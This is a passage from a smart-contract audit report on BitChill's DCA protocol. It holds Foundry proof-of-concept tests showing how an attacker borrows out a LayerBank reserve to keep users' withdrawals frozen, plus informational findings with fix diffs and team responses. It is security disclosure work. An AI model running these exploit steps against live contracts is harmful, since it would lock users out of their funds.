            // Unlock block: under the fix the bot may not activate here, so users go first.
            vm.prank(vUsdt0U);
            dca.withdrawToken(USDT0, vUsdt0, 10e6);
            ++usdt0Exits;
            if (c == 0) {
                vm.prank(vIdleU);
                dca.withdrawToken(DOC, vIdle, type(uint256).max);
            }
            if (c == CYCLES - 1) {
                // Taken last, so the batch rows stay funded and the batch keeps failing only on the reserve.
                vm.prank(vLendU);
                dca.withdrawLendingShares(DOC, LB);
            }
            _nextBlock(); // bot activates from unlock + 1
        }
        assertEq(failed, CYCLES, "attack still running: every batch failed");
        assertEq(usdt0Exits, CYCLES, "a victim exits in every unlock block");
        assertEq(IERC20(USDT0).balanceOf(vUsdt0U), 10e6 * CYCLES, "USDT0 victim received funds");
        assertEq(IERC20(DOC).balanceOf(vIdleU), 1_000 ether, "idle-DOC victim exited in full");
        assertGt(IERC20(A_DOC).balanceOf(vLendU), 999 ether, "DOC-lending victim took its aDOC");
    }

    /*//////////////////////////////////////////////////////////////
                              HELPERS
    //////////////////////////////////////////////////////////////*/

    function _usdt0Uniswap() internal pure returns (IPurchaseUniswap.UniswapSettings memory s) {
        uint24[] memory fees = new uint24[](1);
        fees[0] = 3000;
        s = IPurchaseUniswap.UniswapSettings({
            wrbtc: IWRBTC(WRBTC),
            swapRouter: IUniswapV3SwapRouter(ROUTER),
            swapIntermediateTokens: new address[](0),
            swapPoolFeeRates: fees,
            mocOracle: ICoinPairPrice(MOC_ORACLE)
        });
    }

    function _create(address user, address token, uint256 deposit, uint256 purchase, uint256 route)
        internal
        returns (uint64 id)
    {
        deal(token, user, IERC20(token).balanceOf(user) + deposit);
        address handler = ops.getHandler(token, route);
        vm.startPrank(user);
        IERC20(token).approve(handler, deposit);
        dca.createDcaSchedule(token, deposit, purchase, 1 days, route);
        vm.stopPrank();
        id = uint64(dca.getSchedulesCreatedCount());
    }

    function _batch() internal view returns (IDcaManager.Batch memory) {
        uint64[] memory ids = new uint64[](2);
        ids[0] = vLend;
        ids[1] = vLend2;
        return IDcaManager.Batch({scheduleIds: ids, token: DOC, routeIndex: LB, minRbtcOut: 0, quotedStablecoinIn: 0});
    }

    function _nextBlock() internal {
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + BLOCK_TIME);
    }

    function _rollTo(uint256 n) internal {
        while (block.number < n) _nextBlock();
    }

    /// @dev R66's trigger for window mode: same-block edits of the attacker's own rows ahead of the batch.
    function _pushBotIntoWindowMode() internal {
        uint64[] memory ids = new uint64[](2);
        ids[0] = vLend;

        vm.prank(attacker);
        dca.setSchedulePaused(DOC, a1, true);
        ids[1] = a1;
        _expectBatchRevert(ids, IDcaManager.DcaManager__SchedulePaused.selector);
        _nextBlock();

        vm.prank(attacker);
        dca.deleteDcaSchedule(DOC, a2, 1);
        ids[1] = a2;
        _expectBatchRevert(ids, IDcaManager.DcaManager__InexistentSchedule.selector);
        _nextBlock();

        vm.prank(attacker);
        dca.withdrawToken(DOC, a3, 90 ether);
        ids[1] = a3;
        _expectBatchRevert(ids, IDcaManager.DcaManager__ScheduleBalanceNotEnoughForPurchase.selector);
        _nextBlock();
    }

    function _expectBatchRevert(uint64[] memory ids, bytes4 sel) internal {
        IDcaManager.Batch memory b =
            IDcaManager.Batch({scheduleIds: ids, token: DOC, routeIndex: LB, minRbtcOut: 0, quotedStablecoinIn: 0});
        (bool ok, bytes memory err) = _tryBatch(b);
        assertFalse(ok);
        assertEq(bytes4(err), sel, "the revert names the attacker's row");
    }

    function _tryBatch(IDcaManager.Batch memory b) internal returns (bool ok, bytes memory err) {
        vm.prank(swapper);
        (ok, err) = address(dca).call(abi.encodeCall(IDcaManager.batchBuyRbtc, (b)));
    }

    /// @dev The bot's protected batch in the block after activation. True if it failed on the empty reserve:
    ///      Pool.withdraw panics with arithmetic underflow. The revert names no schedule.
    function _botBatchFailsOnEmptyReserve() internal returns (bool) {
        (bool ok, bytes memory err) = _tryBatch(_batch());
        if (ok) return false;
        assertEq(err, abi.encodeWithSignature("Panic(uint256)", uint256(0x11)), "cause: empty DOC reserve");
        return true;
    }

    function _simulationFailsOnEmptyReserve(IDcaManager.Batch memory b) internal returns (bool) {
        uint256 snap = vm.snapshot();
        (bool ok, bytes memory err) = _tryBatch(b);
        vm.revertTo(snap);
        return !ok && keccak256(err) == keccak256(abi.encodeWithSignature("Panic(uint256)", uint256(0x11)));
    }

    /// @dev The bot re-arms as the first transaction of the current block. Returns the new unlock block.
    function _botActivatesFirstInBlock() internal returns (uint256 unlock) {
        assertTrue(dca.canActivateProtectedPurchaseWindow(), "preflight view says true");
        vm.prank(swapper);
        dca.activateProtectedPurchaseWindow();
        unlock = dca.getUserMutationsAllowedFromBlock();
        assertEq(unlock, block.number + WINDOW, "lock ends 5 blocks later");
    }

    function _supplyCollateral() internal {
        deal(USDT0, attacker, 25_000e6);
        vm.startPrank(attacker);
        IERC20(USDT0).approve(LB_POOL, type(uint256).max);
        ILayerBankPoolLite(LB_POOL).supply(USDT0, 25_000e6, attacker, 0);
        IERC20(DOC).approve(LB_POOL, type(uint256).max);
        vm.stopPrank();
    }

    /// @dev Borrow the DOC reserve down to 1 DOC of free cash.
    function _borrow() internal returns (uint256 amt) {
        amt = ILayerBankPoolLite(LB_POOL).getVirtualUnderlyingBalance(DOC) - 1 ether;
        vm.prank(attacker);
        ILayerBankPoolLite(LB_POOL).borrow(DOC, amt, 2, 0, attacker);
    }

    function _borrowOutReserve() internal returns (uint256 amt) {
        _supplyCollateral();
        amt = _borrow();
        assertLt(ILayerBankPoolLite(LB_POOL).getVirtualUnderlyingBalance(DOC), 200 ether, "below the 200 DOC batch");
    }

    /// @dev Repay the whole debt; returns DOC paid (principal + interest).
    function _repayAll() internal returns (uint256 paid) {
        uint256 owed = IERC20(docDebtToken).balanceOf(attacker);
        deal(DOC, attacker, owed + 1 ether);
        vm.prank(attacker);
        ILayerBankPoolLite(LB_POOL).repay(DOC, type(uint256).max, 2, attacker);
        paid = owed + 1 ether - IERC20(DOC).balanceOf(attacker);
        assertEq(IERC20(docDebtToken).balanceOf(attacker), 0, "debt repaid");
    }

    /// @dev LayerBank getReserveData word 4 = current variable borrow rate (ray, per year).
    function _docBorrowRateRay() internal view returns (uint256 r) {
        (bool ok, bytes memory rd) = LB_POOL.staticcall(abi.encodeWithSignature("getReserveData(address)", DOC));
        require(ok, "getReserveData");
        assembly {
            r := mload(add(rd, add(0x20, mul(4, 0x20))))
        }
    }

    /// @dev One guarded call; counts it as refused only on the exact UserMutationsLocked selector.
    function _lockedCall(address user, bytes memory callData) internal {
        ++attempts;
        vm.prank(user);
        (bool ok, bytes memory err) = address(dca).call(callData);
        if (!ok && err.length >= 4 && bytes4(err) == IDcaManager.DcaManager__UserMutationsLocked.selector) {
            ++refused;
        }
    }

    /// @dev Four exits on three routes, including the in-kind lending exit.
    function _victimsTryToExit() internal {
        _lockedCall(vLendU, abi.encodeCall(IDcaManager.withdrawLendingShares, (DOC, LB)));
        _lockedCall(vIdleU, abi.encodeCall(IDcaManager.withdrawToken, (DOC, vIdle, type(uint256).max)));
        _lockedCall(vUsdt0U, abi.encodeCall(IDcaManager.withdrawToken, (USDT0, vUsdt0, 100e6)));
        _lockedCall(vUsdt0U, abi.encodeCall(IDcaManager.deleteDcaSchedule, (USDT0, vUsdt0, 0)));
    }

    /// @dev Victims try in the current block and every following block before `n`; ends at block `n`.
    function _victimsTryEveryBlockUntil(uint256 n) internal {
        while (block.number < n) {
            _victimsTryToExit();
            _nextBlock();
        }
    }

    function _assertVictimsGotNothing() internal {
        assertEq(IERC20(A_DOC).balanceOf(vLendU), 0, "DOC-lending victim got no aDOC");
        assertEq(IERC20(DOC).balanceOf(vIdleU), 0, "idle-DOC victim got no DOC");
        assertEq(IERC20(USDT0).balanceOf(vUsdt0U), 0, "USDT0 victim got no USDT0");
        assertEq(dca.getDcaSchedule(USDT0, vUsdt0).tokenBalance, 1_000e6, "USDT0 victim still booked 1,000");
    }

    function _assertVictimsExitNow(uint256 minADoc) internal {
        vm.prank(vIdleU);
        dca.withdrawToken(DOC, vIdle, type(uint256).max);
        assertEq(IERC20(DOC).balanceOf(vIdleU), 1_000 ether, "idle-DOC victim exits in full");
        vm.prank(vUsdt0U);
        dca.withdrawToken(USDT0, vUsdt0, 100e6);
        assertEq(IERC20(USDT0).balanceOf(vUsdt0U), 100e6, "USDT0 victim withdraws");
        vm.prank(vLendU);
        dca.withdrawLendingShares(DOC, LB);
        assertGt(IERC20(A_DOC).balanceOf(vLendU), minADoc, "DOC-lending victim takes its aDOC");
    }
}
```

Expected output:

```text
Ran 6 tests for test/audit/L01_WindowRearmFreeze.t.sol:L01_WindowRearmFreeze
[PASS] test_borrowOutAndRearmingBot_freezeEveryExit() (gas: 1927686)
Logs:
  DOC borrowed (wei) 13291645154060675520906
  blocks frozen 30
  seconds frozen (24 s blocks) 720
  victim exit attempts refused 120 of 120
  attacker interest over the freeze (DOC wei) 60689716608594532

[PASS] test_control_noBorrow_batchBuysAndVictimsExit() (gas: 1232056)
[PASS] test_control_noRearmingBot_victimsExit() (gas: 1256085)
[PASS] test_fix_oneBlockGap_victimsExit() (gas: 2206228)
[PASS] test_heldBorrow_interestMatchesFormula() (gas: 2811927)
Logs:
  borrow rate at full utilization (bps/yr) 1999
  seconds held / elapsed 576 720
  interest paid (DOC wei) 48551751121914359
  formula B*r*t/365d (DOC wei) 48551736496730045
  cost per day (DOC wei) 5826210134629723080

[PASS] test_sameBlockBorrowRepay_zeroInterest_everyExitRefused() (gas: 2746476)
Logs:
  interest paid over 6 cycles (DOC wei) 0
  victim exit attempts refused 120 of 120

Suite result: ok. 6 passed; 0 failed; 0 skipped
```

## Recommendation

Leave the unlock block to users on-chain, and make the preflight view agree with the activation check.

```diff
 function activateProtectedPurchaseWindow() external override onlySwapper {
     uint256 userMutationsAllowedFromBlock = s_userMutationsAllowedFromBlock;
-    if (block.number < userMutationsAllowedFromBlock) {
-        revert DcaManager__ProtectedPurchaseWindowStillActive(userMutationsAllowedFromBlock);
+    // The unlock block belongs to users: activation is allowed only from the block after it.
+    if (block.number <= userMutationsAllowedFromBlock) {
+        revert DcaManager__ProtectedPurchaseWindowNotYetActivatable(userMutationsAllowedFromBlock + 1);
     }
 
     unchecked {
         userMutationsAllowedFromBlock = block.number + PROTECTED_PURCHASE_WINDOW_BLOCKS;
     }
     s_userMutationsAllowedFromBlock = userMutationsAllowedFromBlock;
     emit DcaManager__ProtectedPurchaseWindowActivated(msg.sender, userMutationsAllowedFromBlock);
 }

 function canActivateProtectedPurchaseWindow() external view override returns (bool) {
-    return block.number >= s_userMutationsAllowedFromBlock;
+    return block.number > s_userMutationsAllowedFromBlock;
 }
```

- Declare `DcaManager__ProtectedPurchaseWindowNotYetActivatable(uint256 activatableFromBlock)` in `IDcaManager`. `ProtectedPurchaseWindowStillActive` would be misleading in the unlock block, where no window is live.
- At the initial state (`s_userMutationsAllowedFromBlock == 0`) the new check still allows activation from block 1, so nothing else changes.
- Update the documents that state the old rule: `PROPERTIES.md` GL-26 (`>` instead of `>=`), `AGENTS.md:85` (invariant 10), R66:130 ("from `N + 6`" instead of "immediately"), and `test/unit/ProtectedPurchaseWindowTest.t.sol:110-113`, which should expect the new revert at `allowedFromBlock` and activate at `allowedFromBlock + 1`.

With this change every cycle leaves at least one block in which a user's guarded call always succeeds, whatever RPC tag the bot uses. The window itself is unchanged, so the batch protection R66 was built for still holds.

Off-chain, whether or not the code changes: the bot should not send an activation until the head is at least the unlock block plus one. If the code stays as it is, R66:45-46 should also allow a re-arm only after a failure that names a schedule, not after a venue revert such as an empty reserve.

## References

- `AUDIT_GUIDE.md:133-140`, `docs/relaunch/IMPLEMENTATION_ORDER.md:1485` and earlier reviews of the codebase discuss chained windows. Each frames the risk as a leaked or misbehaving swapper key that `revokeSwapper` ends, and BitChill accepted it on that basis, with no mandatory gap.
- This finding is different. The bot does not misbehave: it follows R66's own re-arm schedule, the one the team's unit test uses. The trigger is supplied by any user with collateral, and it defeats the documented simulate step. The decision to have no gap therefore rests on an unstated assumption about the bot's re-arm latency, and the documented latency is the one under which the freeze holds.

## Team Response

Acknowledged.

We agree with Low. Our R66 specification permits immediate reactivation after an unrelated purchase failure. That wording permits the retry loop modeled in this report.

The contract mechanism is correct: activation is allowed in the unlock block. The contract does not guarantee an intervening unlocked block. A swapper that repeatedly activates first can keep the guarded calls unavailable.

The prepared V2 bot does not activate protected purchase windows. Its execution tests explicitly assert that it does not call `activateProtectedPurchaseWindow`. That avoids the loop today, but the specification should not have permitted it. We retain the current contract rule. The risk includes an operator policy without malicious intent. Any future automatic activation policy requires a separate review and must not repeatedly lock all routes after venue failures.

Done in `f530de4f` (PR #202). R66 has a dated amendment: no automatic reactivation of the window after a venue failure. `AUDIT_GUIDE.md` covers the worst case for a swapper key: it can chain windows and block pause, edit, delete and withdrawals while it does. Revoking that swapper stops it opening further windows; an active window still expires at its recorded unlock block. The contract rule is unchanged.

# [I-01] `addSwapper` and `revokeSwapper` succeed and log events when nothing changes

## Severity

Informational

## Location

`OperationsAdmin.sol#L134-L143`

## Description

Neither function checks the current state before writing, so both always succeed and always emit their event. Re-adding an existing swapper logs `SwapperAdded`. Revoking an address that was never a swapper, including `address(0)`, logs `SwapperRevoked`. `setDepositsPaused` in the same contract does reject an unchanged state with `OperationsAdmin__DepositsPauseUnchanged`, so the two swapper setters are inconsistent with it.

## Affected code

```solidity
// src/OperationsAdmin.sol:134-143
    function addSwapper(address swapper) external onlyOwner {
        s_swappers[swapper] = true;
        emit OperationsAdmin__SwapperAdded(swapper);
    }

    /// @inheritdoc IOperationsAdmin
    function revokeSwapper(address swapper) external onlyOwner {
        s_swappers[swapper] = false;
        emit OperationsAdmin__SwapperRevoked(swapper);
    }
```

## Impact

During a leaked-key incident, the Safe may revoke a mistyped address. The transaction succeeds and monitoring sees `SwapperRevoked`, but the real key stays on the allowlist. While it stays there, it can keep chaining protected windows that lock users out of withdrawals and activate any allowlisted Dex path. Monitoring that rebuilds the allowlist from events also records changes that never happened.

## Recommendation

```diff
// src/OperationsAdmin.sol:134-143
    function addSwapper(address swapper) external onlyOwner {
++      if (swapper == address(0) || s_swappers[swapper]) revert OperationsAdmin__SwapperUnchanged(swapper, true);
        s_swappers[swapper] = true;
        emit OperationsAdmin__SwapperAdded(swapper);
    }

    function revokeSwapper(address swapper) external onlyOwner {
++      if (!s_swappers[swapper]) revert OperationsAdmin__SwapperUnchanged(swapper, false);
        s_swappers[swapper] = false;
        emit OperationsAdmin__SwapperRevoked(swapper);
    }
// src/interfaces/IOperationsAdmin.sol (errors)
++  error OperationsAdmin__SwapperUnchanged(address swapper, bool allowed);
```

## Team Response

Fixed.

Valid (Informational). Fixed in `7e888964`, merged to `main` in `c19d9a8f` (PR #198). `addSwapper` reverts `OperationsAdmin__SwapperUnchanged(swapper, true)` for a current swapper and `OperationsAdmin__SwapperIsZeroAddress()` for `address(0)`. `revokeSwapper` reverts `OperationsAdmin__SwapperUnchanged(swapper, false)` for a non-swapper, as `setDepositsPaused` already does for an unchanged state. Each `SwapperAdded`/`SwapperRevoked` event is now a real transition, and a mistyped revocation fails visibly instead of logging a change that did not happen.

A later commit in the same PR, `b4dc6d2e`, renames the mapping `s_swappers` to `s_isSwapper`, so current `main` shows the new name on these lines. The rename compiles to identical runtime and creation code.

# [I-02] Eight configuration setters succeed and log a change when the new value equals the current one

## Severity

Informational

## Location

`PurchaseUniswap.sol#L148-L185`, `DcaManager.sol#L401-L424`, `PurchaseFees.sol#L63-L82`

## Description

None of these functions compares the new value with the stored one, so each always succeeds and always emits its event:

- `PurchaseUniswap.setPurchasePath` (`PurchaseUniswap.sol:148-160`). The owner or any swapper can call it. Re-sending the active path emits `PurchaseUniswap__NewPathSet`.
- `PurchaseUniswap.setMocOracle` (`PurchaseUniswap.sol:179-185`) emits `PurchaseUniswap__OracleUpdated(old, new)` with `old == new`.
- `PurchaseUniswap.setAmountOutMinimumPercent` (`PurchaseUniswap.sol:163-167`) and `setAmountOutMinimumSafetyCheck` (`PurchaseUniswap.sol:170-176`) emit `oldValue == newValue`.
- `PurchaseFees.setFeeCollector` (`PurchaseFees.sol:78-82`) emits `PurchaseFees__FeeCollectorAddressSet` for the current collector.
- `DcaManager.setMinPurchasePeriod` (`DcaManager.sol:401-409`), `setMaxSchedulesPerToken` (`DcaManager.sol:412-415`) and `setTokenMinPurchaseAmount` (`DcaManager.sol:418-424`).

The event NatSpec describes each emit as a change: "Owner changed the swap-time oracle floor", "Owner pointed the min-out oracle at a new MoC BTC/USD feed", "Owner changed the per-token schedule cap". `IPurchaseUniswap.setPurchasePath` says it will "Replace the Uniswap V3 path". A no-op write logs the same event as a real change.

The rest of the codebase already rejects or skips unchanged writes. `setDepositsPaused` reverts with `OperationsAdmin__DepositsPauseUnchanged`. `setPurchasePathAllowed` reverts with `PurchaseUniswap__PurchasePathPermissionUnchanged`. `setFeeRateParams` emits only for the fields that changed (`PurchaseFees.sol:63-74`). The eight setters above are inconsistent with them.

## Affected code

```solidity
// src/PurchaseUniswap.sol:148-160
    function setPurchasePath(address[] memory intermediateTokens, uint24[] memory poolFeeRates) external override {
        bytes memory newPath = _encodePurchasePath(intermediateTokens, poolFeeRates);
        bytes32 pathHash = keccak256(newPath);
        if (!s_purchasePathAllowed[pathHash]) {
            revert PurchaseUniswap__PurchasePathNotAllowed(pathHash);
        }
        if (msg.sender != owner()) {
            if (!IDcaManager(i_dcaManager).i_operationsAdmin().isSwapper(msg.sender)) {
                revert PurchaseUniswap__UnauthorizedPurchasePathSetter(msg.sender);
            }
        }
        _setPurchasePath(intermediateTokens, poolFeeRates, newPath); // no check against s_swapPath
    }

// src/PurchaseUniswap.sol:179-185
    function setMocOracle(address newOracle) external override onlyOwner {
        if (newOracle == address(0)) {
            revert PurchaseUniswap__InvalidOracleAddress();
        }
        emit PurchaseUniswap__OracleUpdated(address(s_mocOracle), newOracle); // old == new is not rejected
        s_mocOracle = ICoinPairPrice(newOracle);
    }

// src/PurchaseFees.sol:78-82
    function setFeeCollector(address feeCollector) external override onlyOwner {
        if (feeCollector == address(0)) revert PurchaseFees__InvalidFeeCollector();
        s_feeCollector = feeCollector;
        emit PurchaseFees__FeeCollectorAddressSet(feeCollector);
    }

// src/DcaManager.sol:412-415
    function setMaxSchedulesPerToken(uint256 maxSchedulesPerToken) external override onlyOwner {
        s_protocolSettings.maxSchedulesPerToken = maxSchedulesPerToken.toUint16();
        emit DcaManager__MaxSchedulesPerTokenModified(maxSchedulesPerToken);
    }
```

## Impact

No funds are at risk. The effect is on the operator and on monitoring:

- **Rotation that did not happen.** The Safe means to rotate a compromised fee collector, or to move off a faulty oracle, but pastes the current address. The transaction succeeds and logs `FeeCollectorAddressSet` or `OracleUpdated`. Monitoring records a rotation, while every handler keeps crediting fees to the compromised collector, or keeps reading the faulty oracle. A revert would have shown the mistake right away.
- **Swapper-triggered noise.** `setPurchasePath` is the only setter here that a swapper can call. The bot, or a leaked swapper key, can re-send the active path on all four Dex handlers as often as it likes. Each call logs `NewPathSet`, which monitoring reads as a path activation. Path switches are one of the actions `AUDIT_GUIDE.md` lists for a leaked swapper key, so false path-switch alerts hide the real ones.
- **Event-sourced state.** An indexer that rebuilds configuration history from these events records changes that never happened.

## Recommendation

Reject unchanged writes, as `setDepositsPaused` and `setPurchasePathAllowed` already do:

```diff
// src/PurchaseUniswap.sol:148-160
    function setPurchasePath(address[] memory intermediateTokens, uint24[] memory poolFeeRates) external override {
        bytes memory newPath = _encodePurchasePath(intermediateTokens, poolFeeRates);
        bytes32 pathHash = keccak256(newPath);
        if (!s_purchasePathAllowed[pathHash]) {
            revert PurchaseUniswap__PurchasePathNotAllowed(pathHash);
        }
++      if (keccak256(s_swapPath) == pathHash) revert PurchaseUniswap__PurchasePathUnchanged(pathHash);
        ...
    }

// src/PurchaseUniswap.sol:179-185
    function setMocOracle(address newOracle) external override onlyOwner {
        if (newOracle == address(0)) {
            revert PurchaseUniswap__InvalidOracleAddress();
        }
++      if (newOracle == address(s_mocOracle)) revert PurchaseUniswap__OracleUnchanged(newOracle);
        ...
    }

// src/PurchaseFees.sol:78-82
    function setFeeCollector(address feeCollector) external override onlyOwner {
        if (feeCollector == address(0)) revert PurchaseFees__InvalidFeeCollector();
++      if (feeCollector == s_feeCollector) revert PurchaseFees__FeeCollectorUnchanged(feeCollector);
        ...
    }
```

Apply the same check to `setAmountOutMinimumPercent`, `setAmountOutMinimumSafetyCheck`, `setMinPurchasePeriod`, `setMaxSchedulesPerToken` and `setTokenMinPurchaseAmount`, each with its own `...Unchanged` error on the matching interface.

## Team Response

Fixed.

Valid as Informational. This extends I-01 to the other configuration setters.

Fixed in `fc91d74b` and `5adff28f` (PR #200). Seven setters now revert with their own `…Unchanged` error when the value does not change: `setPurchasePath`, `setMocOracle`, `setAmountOutMinimumPercent`, `setFeeCollector`, `setMinPurchasePeriod`, `setMaxSchedulesPerToken` and `setTokenMinPurchaseAmount`. Unauthorized and invalid calls keep their original errors, and `setFeeRateParams` already writes only what changes. `UnchangedConfigurationTest` covers each setter.

The eighth setter named in the finding, `setAmountOutMinimumSafetyCheck`, no longer exists; see I-16.

# [I-03] No deployed contract declares a `@custom:security-contact`

## Severity

Informational

## Location

`DcaManager.sol#L23`, `OperationsAdmin.sol#L22`, `IdleDocHandlerMoc.sol#L14`, `IdleHandlerDex.sol#L15`, `LayerBankDocHandlerMoc.sol#L16`, `LayerBankHandlerDex.sol#L15`

## Description

- **What happens:** None of the 17 contracts in `src/` carries a `@custom:security-contact` NatSpec tag. That includes the contracts `DeployFinal` deploys: `DcaManager`, `OperationsAdmin` and the six handlers. The disclosure contact exists only in `SECURITY.md`, which does not ship with the verified source.
- **Effect:** Block explorers show this tag with verified source, so it is the usual place a researcher looks for a disclosure contact. A researcher who finds a bug in the deployed contracts gets no contact from them.
- **Bound:** No funds are at risk. The contracts are immutable, so the tag can only be added before deployment.

## Recommendation

Add `@custom:security-contact` with the `SECURITY.md` address to the contract-level NatSpec of each contract `DeployFinal` deploys, before the frozen commit is deployed.

## Team Response

Fixed.

Accepted. Fixed in `f530de4f` (PR #202). The `@custom:security-contact` tag, `security@bitchill.app`, is on the six concrete contracts we deploy, and `SECURITY.md` gives the same address.

# [I-04] Lending payouts can exceed the request by 1 wei

## Severity

Informational

## Location

`LendingHandler.sol#L159-L177`, `LendingHandler.sol#L290`, `DcaManager.sol#L246-L247`

## Description

Shares are debited rounded up, and LayerBank's exact-burn sizing can pay one wei above the request, while the comments say the payout "may be less". On the fork 9 of 40 withdrawals and 15 of 24 interest payouts paid 1 wei more, and a delete reported `refundedAmount = tokenBalance + 1`. Schedules are debited the request, so nothing drifts; only an indexer that trusts `refundedAmount <= tokenBalance` is misled.

## Recommendation

Say "may differ by one wei" in the comments, or cap the payout:

```diff
+        uint256 requested = withdrawalAmount;
         withdrawalAmount = _redeemShares(user, userShares, withdrawalAmount, exchangeRate);
+        if (withdrawalAmount > requested) withdrawalAmount = requested;
```

## Proof of concept

`test_I04_principalPayoutAboveRequest`, `test_I04_interestPayoutAboveQuote`, `test_I04_deleteRefundAboveTokenBalance`, from the researcher's Foundry file `test/audit/Informational.t.sol`, run on a Rootstock fork at block 9418778 (`forge test --match-path test/audit/Informational.t.sol --fork-url "$RSK_MAINNET_RPC_URL" --fork-block-number 9418778`). The file's shared set-up and mocks are not repeated here.

**test/audit/Informational.t.sol**

```solidity
// I-04: 9 of 40 withdrawals pay request + 1 wei
function test_I04_principalPayoutAboveRequest() public {
    _assign(DOC, LB, address(_mocLb()));
    uint64 id = _create(alice, DOC, 1_000 ether, 100 ether, LB);
    uint256 hits;
    for (uint256 k; k < 40; ++k) {
        uint256 w = 100 ether + k;
        uint256 s = vm.snapshot();
        uint256 u0 = _bal(DOC, alice);
        vm.prank(alice);
        dca.withdrawToken(DOC, id, w);
        uint256 paid = _bal(DOC, alice) - u0;
        assertEq(dca.getDcaSchedule(DOC, id).tokenBalance, 1_000 ether - w);
        assertGe(paid, w);
        assertLe(paid, w + 1);
        if (paid > w) ++hits;
        vm.revertTo(s);
    }
    assertEq(hits, 9);
}

// I-04: 15 of 24 interest payouts are quote + 1 wei
function test_I04_interestPayoutAboveQuote() public {
    _assign(DOC, LB, address(_mocLb()));
    address[24] memory us;
    for (uint256 i; i < 24; ++i) {
        us[i] = makeAddr(string.concat("u", vm.toString(i)));
        _create(us[i], DOC, 1_000 ether + i * 7_919 + 13, 100 ether, LB);
    }
    vm.warp(block.timestamp + 1 days);
    (address[] memory t, uint256[] memory r) = _one(DOC, LB);
    uint256 over;
    for (uint256 i; i < 24; ++i) {
        uint256 q = dca.getAccruedInterest(us[i], DOC, LB);
        vm.prank(us[i]);
        dca.withdrawAllAccumulatedInterest(t, r);
        uint256 paid = _bal(DOC, us[i]);
        assertGe(paid, q);
        assertLe(paid, q + 1);
        if (paid > q) ++over;
    }
    assertEq(over, 15);
}

// I-04: a delete refunds tokenBalance + 1
function test_I04_deleteRefundAboveTokenBalance() public {
    _assign(DOC, LB, address(_mocLb()));
    _create(alice, DOC, 1_000 ether, 100 ether, LB);
    bool found;
    for (uint256 k; k < 60 && !found; ++k) {
        uint256 tb = 50 ether + k;
        uint64 id = _create(alice, DOC, tb, 25 ether, LB);
        uint256 s = vm.snapshot();
        uint256 u0 = _bal(DOC, alice);
        vm.recordLogs();
        vm.prank(alice);
        dca.deleteDcaSchedule(DOC, id, 1);
        uint256 paid = _bal(DOC, alice) - u0;
        (, uint256 refunded) =
            _last(vm.getRecordedLogs(), address(dca), IDcaManager.DcaManager__DcaScheduleDeleted.selector);
        assertEq(refunded, paid);
        if (paid > tb) {
            found = true;
            assertEq(paid, tb + 1);
        }
        vm.revertTo(s);
        if (!found) {
            vm.prank(alice);
            dca.deleteDcaSchedule(DOC, id, 1);
        }
    }
    assertTrue(found);
}
```

## Team Response

Fixed.

Accepted as a documentation correction. A measured payout can exceed the requested amount because the share conversion rounds. We retain the exact share-consumption checks and measured payout.

Fixed in the documentation in `f530de4f` and `7bffa4af` (PR #202): the wording that suggested a payout can only be smaller is removed, and deletion's `refundedAmount` is documented as measured cash that can differ from booked principal.

# [I-05] Reviewer docs drift from the code

## Severity

Informational

## Location

`PROPERTIES.md#L144`, `AGENTS.md#L81`, `AUDIT_GUIDE.md#L142`

## Description

SP-51 says "seven guarded calls"; `DcaManager.sol:59` and the `whenUserMutationsAllowed` uses say eight. `AGENTS.md:81` says slot 0 is "every field a purchase touches", but a purchase also reads slot 1. `AUDIT_GUIDE.md:142` says "nine" ownable deployments; `ADDRESSES.md:5` says eight. `IMPLEMENTATION_ORDER.md:1640` says "`uint112` × 2 + `uint16` × 2", but `PurchaseFees.sol:31-33` has one `uint112`; `:1653` names `setFeeCollectorAddress`, now `setFeeCollector`.

## Recommendation

Correct the five sentences.

## Team Response

Fixed.

Accepted. Fixed in the documentation in `f530de4f` and `7bffa4af` (PR #202): the guarded-call count, storage description, deployment count, fee packing, and renamed setter reference are corrected.

# [I-06] Batch entry points have no reentrancy lock

## Severity

Informational

## Location

`DcaManager.sol#L384-L396`, `PurchaseUniswap.sol#L246-L258`, `PurchaseMoc.sol#L51-L57`

## Description

Both batch entry points lack `nonReentrant`, and buyers are credited the handler's balance change across the venue call. If code inside that call makes a user claim rBTC from the same handler, buyers are credited that much less and the difference stays on the handler, owed to no one. In the test alice's and bob's credits fell by 49.92% and 7.62e15 wei of WRBTC was stranded. No callback exists today; this needs an issuer upgrade or the owner allowlisting a hooked token path. A double-credited nested purchase may follow from the same gap (not demonstrated).

## Recommendation

Add `nonReentrant` to both (about 300 Rootstock gas) and update `AGENTS.md` invariant 6 and `AUDIT_GUIDE.md:171-177`.

```diff
-    function batchBuyRbtc(Batch calldata batch) external override onlySwapper {
+    function batchBuyRbtc(Batch calldata batch) external override onlySwapper nonReentrant {
```

## Proof of concept

`test_I09_midBatchClaimUnderCredits`, from the researcher's Foundry file `test/audit/Informational.t.sol`, run on a Rootstock fork at block 9418778 (`forge test --match-path test/audit/Informational.t.sol --fork-url "$RSK_MAINNET_RPC_URL" --fork-block-number 9418778`). The file's shared set-up and mocks are not repeated here.

**test/audit/Informational.t.sol**

```solidity
// I-06: a claim inside the swap under-credits the buyers
function test_I09_midBatchClaimUnderCredits() public {
    dx = _dexIdle(USDT0, _uni0(), 250e6);
    _assign(USDT0, 0, address(dx));
    address poolA = _i09Pools();
    Claimant cl = new Claimant(dca, USDT0);
    _ok(_b(USDT0, 0, _ids(_create(address(cl), USDT0, 1_000e6, 500e6, 0)), 0, 0));
    uint256 c = dx.getAccumulatedRbtcBalance(address(cl));
    IDcaManager.Batch memory b =
        _b(USDT0, 0, _ids(_create(alice, USDT0, 1_000e6, 500e6, 0), _create(bob, USDT0, 1_000e6, 500e6, 0)), 0, 0);
    address[] memory mid = new address[](1);
    mid[0] = address(usd);
    uint24[] memory f = new uint24[](2);
    (f[0], f[1]) = (3000, 3000);
    dx.setPurchasePathAllowed(mid, f, true);
    dx.setPurchasePath(mid, f);

    uint256 s = vm.snapshot();
    _ok(b);
    uint256[4] memory ctl = _i09State(cl);
    vm.revertTo(s);

    uint256 cl0 = address(cl).balance;
    usd.arm(poolA, address(cl));
    _ok(b);
    assertTrue(cl.lastClaimOk());
    assertEq(address(cl).balance - cl0, c);
    uint256[4] memory atk = _i09State(cl);
    uint256 lossAB = ctl[0] - atk[0] + ctl[1] - atk[1];
    assertGt(ctl[0] - atk[0], 0);
    assertGt(ctl[1] - atk[1], 0);
    assertApproxEqAbs(lossAB + ctl[2] - atk[2], c, 4);
    assertEq(lossAB * 10_000 / (ctl[0] + ctl[1]), 4992);
    assertApproxEqAbs(atk[3] - ctl[3], c, 4);
